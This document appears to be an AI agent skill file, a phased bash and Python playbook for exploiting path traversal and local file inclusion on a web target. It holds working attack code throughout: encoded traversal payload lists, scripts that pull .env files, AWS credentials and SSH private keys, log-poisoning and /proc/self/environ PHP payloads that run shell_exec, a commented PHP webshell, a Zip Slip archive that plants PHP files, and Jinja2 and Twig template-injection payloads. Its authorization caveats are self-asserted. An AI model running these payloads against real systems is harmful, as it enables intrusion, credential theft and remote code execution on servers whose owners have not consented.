---
name: traversal-advanced
description: "Invoke this skill when the task is finding directory traversal, arbitrary file read, and local file inclusion vulnerabilities on an authorized target beyond basic ../ sequences: null byte injection to bypass extension filters, URL/double-URL/Unicode encoding bypasses, PHP wrapper chains (php://filter base64 → source disclosure, php://input → code exec, data:// → code exec), LFI to RCE via log poisoning (access.log, auth.log, SSH authorized_keys), /proc/self/environ RCE, zip slip in archive extraction endpoints, server-side template injection path traversal, and Java path traversal (WEB-INF/web.xml). Bug bounty and authorized engagement use only."
---

# Advanced Directory Traversal and Arbitrary File Read

Under an **authorized** engagement, exploit path traversal vulnerabilities to read sensitive server files and demonstrate the full impact chain (credential disclosure, source code read, LFI → RCE). Start with /etc/passwd or /etc/hostname to confirm traversal, then escalate to config files with credentials, and finally demonstrate RCE only if the LFI-to-RCE chain is feasible and explicitly in scope.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Reading /etc/passwd, /etc/hostname to confirm traversal | Reading files containing real user credentials or private keys that you use |
| Reading application config files (database.yml, .env) to show credentials are exposed | Using discovered credentials to access other systems |
| Demonstrating LFI-to-RCE with a proof-of-concept payload | Executing destructive commands, dropping files, or modifying production systems |

## Phase 1: Traversal probe sequence (all bypass techniques)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Target parameters that commonly contain file paths
TRAVERSE_PARAMS=("file" "path" "page" "template" "include" "document" "dir" "folder" "load" "read" "view" "name" "filename" "filepath" "src" "source" "url" "resource" "action" "config" "lang" "locale" "module" "layout" "theme")
INJECT_ENDPOINT="${TARGET}/api/file"

# Traversal payload variants to try for each parameter
TRAVERSAL_PAYLOADS=(
    # Basic
    "../../../../etc/passwd"
    "../../../etc/passwd"
    "../../etc/passwd"
    # Null byte (bypass .php extension append)
    "../../../../etc/passwd%00"
    "../../../../etc/passwd%00.jpg"
    "../../../../etc/passwd\x00.jpg"
    # URL encoding
    "..%2F..%2F..%2F..%2Fetc%2Fpasswd"
    "..%252F..%252F..%252Fetc%252Fpasswd"
    # Double encoding
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd"
    # Unicode
    "..%c0%af..%c0%afetc%c0%afpasswd"
    "..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd"
    # Mixed slash
    "....//....//....//etc/passwd"
    "..\/..\/..\/etc/passwd"
    # UNC path (Windows)
    "..\\..\\..\\windows\\win.ini"
    "..%5C..%5C..%5Cwindows%5Cwin.ini"
    # Absolute path bypass
    "/etc/passwd"
    "////etc////passwd"
)

for param in "${TRAVERSE_PARAMS[@]}"; do
    for payload in "${TRAVERSAL_PAYLOADS[@]}"; do
        encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${payload}', safe=''))" 2>/dev/null)
        
        # Test as URL parameter
        resp=$(curl -s "${TARGET}/?${param}=${encoded}" -H "Cookie: session=${SESSION}" --max-time 5)
        
        # Success indicators
        if echo "$resp" | grep -qE "root:.*:0:0:|nobody:|daemon:|bin:"; then
            echo "PATH TRAVERSAL via param '${param}', payload '${payload}'"
            echo "$resp" | grep "root:" | head -2
        fi
        
        # Windows success
        if echo "$resp" | grep -qi "for 16-bit app support\|\[extensions\]"; then
            echo "WINDOWS PATH TRAVERSAL via param '${param}', payload '${payload}'"
        fi
    done
done
```

## Phase 2: High-value target files after traversal confirmed

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
TRAVERSE_PARAM="file"  # update with confirmed vulnerable parameter

read_file() {
    local path="$1"
    curl -s "${TARGET}/?${TRAVERSE_PARAM}=../../../../..${path}" \
        -H "Cookie: session=${SESSION}" --max-time 5
}

# Linux system files
echo "=== /etc/passwd ===" && read_file "/etc/passwd" | head -5
echo "=== /etc/shadow ===" && read_file "/etc/shadow" | head -3  # (usually not readable)
echo "=== /proc/version ===" && read_file "/proc/version"
echo "=== /proc/self/environ ===" && read_file "/proc/self/environ" | tr '\0' '\n' | head -20

# Web application config files (credentials)
for config_path in \
    "/var/www/html/.env" \
    "/var/www/html/config/database.php" \
    "/var/www/html/config/app.php" \
    "/app/.env" \
    "/app/config/database.yml" \
    "/app/config/secrets.yml" \
    "/home/app/.env" \
    "/etc/nginx/nginx.conf" \
    "/etc/apache2/apache2.conf" \
    "/var/www/html/wp-config.php" \
    "/app/application.properties" \
    "/app/application.yml"; do
    
    content=$(read_file "$config_path")
    if [ -n "$content" ] && ! echo "$content" | grep -qiE "not found|no such|invalid|error"; then
        echo "=== ${config_path} ==="
        echo "$content" | grep -iE "DB_|DATABASE|password|secret|key|token" | head -5
    fi
done

# Java apps: WEB-INF/web.xml (reveals full class structure + credentials)
read_file "/WEB-INF/web.xml" | head -20
read_file "/WEB-INF/applicationContext.xml" | grep -i "password\|user\|driver" | head -5

# Cloud credentials on server
read_file "/root/.aws/credentials"
read_file "/home/ec2-user/.aws/credentials"
read_file "/home/ubuntu/.aws/credentials"
read_file "/root/.ssh/id_rsa" | head -5
```

## Phase 3: PHP wrapper exploitation

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
TRAVERSE_PARAM="page"

# php://filter — read PHP source code as base64 (bypasses execution)
B64_PAYLOAD="php://filter/convert.base64-encode/resource=index"
resp=$(curl -s "${TARGET}/?${TRAVERSE_PARAM}=${B64_PAYLOAD}" -H "Cookie: session=${SESSION}")
if echo "$resp" | grep -qE "^[A-Za-z0-9+/]+=*$|^PD9waHA"; then
    echo "PHP SOURCE DISCLOSURE via php://filter"
    echo "$resp" | base64 -d 2>/dev/null | grep -iE "password|secret|key|db_pass|token" | head -5
fi

# php://filter with rotation cipher bypass
ROT_PAYLOAD="php://filter/read=string.rot13/resource=index"
curl -s "${TARGET}/?${TRAVERSE_PARAM}=${ROT_PAYLOAD}" -H "Cookie: session=${SESSION}" \
    | tr 'A-Za-z' 'N-ZA-Mn-za-m' | grep -i "password\|secret" | head -3

# Read config.php with filter
curl -s "${TARGET}/?${TRAVERSE_PARAM}=php://filter/convert.base64-encode/resource=../../config" \
    -H "Cookie: session=${SESSION}" | base64 -d 2>/dev/null | grep -iE "password|db_|secret" | head -5

# zip:// — read files inside zip archives
# (if file upload + LFI possible)
# python3 -c "
# import zipfile
# with zipfile.ZipFile('/tmp/shell.zip', 'w') as z:
#     z.writestr('shell.php', '<?php echo shell_exec(\$_GET[\"cmd\"]); ?>')
# "
# Upload shell.zip, then: zip:///path/to/uploads/shell.zip%23shell.php
```

## Phase 4: LFI → RCE via log poisoning

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
TRAVERSE_PARAM="page"

# IMPORTANT: Only attempt on authorized test/staging systems
# Log poisoning modifies server log files

# Step 1: Confirm LFI can read access.log
LOG_PATHS=(
    "/var/log/apache2/access.log"
    "/var/log/apache/access.log"
    "/var/log/nginx/access.log"
    "/var/log/httpd/access_log"
    "/proc/self/fd/1"
    "/proc/self/fd/2"
)

for log in "${LOG_PATHS[@]}"; do
    content=$(curl -s "${TARGET}/?${TRAVERSE_PARAM}=../../../../..${log}" \
        -H "Cookie: session=${SESSION}" --max-time 5)
    if echo "$content" | grep -qE "GET|POST|HTTP/[12]"; then
        echo "READABLE LOG: ${log}"
        LOG_PATH="$log"
        break
    fi
done

# Step 2: Poison the log with PHP code in User-Agent
POISON_UA="<?php echo 'LFI-RCE-PROOF:'.shell_exec('id'); ?>"
curl -s "${TARGET}/" \
    -H "User-Agent: ${POISON_UA}" \
    -H "Cookie: session=${SESSION}" -o /dev/null

# Step 3: Include the poisoned log — PHP will execute the injected code
LFI_RESP=$(curl -s "${TARGET}/?${TRAVERSE_PARAM}=../../../../..${LOG_PATH}" \
    -H "Cookie: session=${SESSION}")

if echo "$LFI_RESP" | grep -q "LFI-RCE-PROOF:"; then
    echo "LFI → RCE VIA LOG POISONING CONFIRMED"
    echo "$LFI_RESP" | grep "LFI-RCE-PROOF:" | head -1
fi

# Step 4: /proc/self/environ poisoning (alternative)
ENVIRON_POISON="EVIL=<?php echo 'PROC-RCE:'.shell_exec('id'); ?>"
curl -s "${TARGET}/" -H "Cookie: session=${SESSION}" \
    -H "X-Custom: ${ENVIRON_POISON}" -o /dev/null
curl -s "${TARGET}/?${TRAVERSE_PARAM}=../../../../proc/self/environ" \
    -H "Cookie: session=${SESSION}" | grep "PROC-RCE"
```

## Phase 5: Zip Slip — archive extraction traversal

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Create a zip with path traversal payload inside
# The archive contains a file at ../../../../var/www/html/uploads/zipslip_proof.txt

python3 - << 'PYEOF'
import zipfile, io

with zipfile.ZipFile('/tmp/zipslip.zip', 'w') as zf:
    # Traversal path inside the archive
    zf.writestr('../../../../var/www/html/uploads/zipslip_proof.txt',
                'ZIP_SLIP_PROOF: Path traversal via archive extraction')
    # Also add a webshell at the web root
    zf.writestr('../../../../var/www/html/uploads/zs_check.php',
                '<?php echo "ZIPSLIP_PHP:" . phpversion(); ?>')

print("Created /tmp/zipslip.zip with traversal payload")
PYEOF

# Upload the zip to an extraction endpoint
curl -s -X POST "${TARGET}/api/import/zip" \
    -H "Cookie: session=${SESSION}" \
    -F "archive=@/tmp/zipslip.zip;type=application/zip" | jq .

# Check if the file was extracted outside the target directory
curl -s "${TARGET}/uploads/zipslip_proof.txt" | grep "ZIP_SLIP_PROOF"
curl -s "${TARGET}/uploads/zs_check.php" | grep "ZIPSLIP_PHP"
# If either returns content → Zip Slip confirmed
```

## Phase 6: Server-Side Template Injection (SSTI) → file read

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# SSTI can reach the filesystem if the template engine has file I/O built-in

# Detect SSTI (math expression that evaluates)
SSTI_PROBES=(
    '{{7*7}}'
    '${7*7}'
    '#{7*7}'
    '<%= 7*7 %>'
    '{{7*"7"}}'
    '{7*7}'
)

for probe in "${SSTI_PROBES[@]}"; do
    encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${probe}'))" 2>/dev/null)
    for param in name q search message subject; do
        resp=$(curl -s "${TARGET}/api/render?${param}=${encoded}" \
            -H "Cookie: session=${SESSION}" --max-time 5)
        if echo "$resp" | grep -q "49\|49.0"; then
            echo "SSTI in '${param}' with '${probe}'"
        fi
    done
done

# Jinja2 (Python) SSTI → file read
JINJA2_READ='{{lipsum.__globals__["os"].popen("cat /etc/passwd").read()}}'
curl -s -X POST "${TARGET}/api/render" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"template\": \"${JINJA2_READ}\"}" | grep "root:"

# Twig (PHP) SSTI → file read
TWIG_READ='{{"/etc/passwd"|file_excerpt(1,10)}}'
curl -s "${TARGET}/api/render?template=${TWIG_READ}" -H "Cookie: session=${SESSION}" | grep "root:"
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | Traversal probing, payload injection | Always available |
| ffuf | Fuzzing LFI paths with dedicated wordlist | `ffuf -w /usr/share/wordlists/dirb/common.txt -u URL/FUZZ` |
| nuclei | LFI/traversal detection templates | `nuclei -t vulnerabilities/lfi/` |
| python3 | Zip Slip archive creation, PHP filter base64 decode | Always available |
| gf | Pattern-based grep: `gf lfi urls.txt` | Available in image |

## Completion self-check

- [ ] All URL parameters, JSON fields, and headers accepting filenames were tested.
- [ ] Multiple traversal payload variants (encoding, null bytes, mixed slashes) were tried.
- [ ] /etc/passwd was used as the first confirmation target.
- [ ] High-value config files (.env, database.yml, wp-config.php) were checked.
- [ ] PHP wrappers (php://filter) were tested if the app uses PHP.
- [ ] Log files were checked for LFI; log poisoning path was explored if logs were readable.
- [ ] Archive extraction endpoints were tested for Zip Slip.
- [ ] Template rendering endpoints were tested for SSTI.
- [ ] Evidence includes the traversal payload, the endpoint, and the first 2 lines of /etc/passwd.
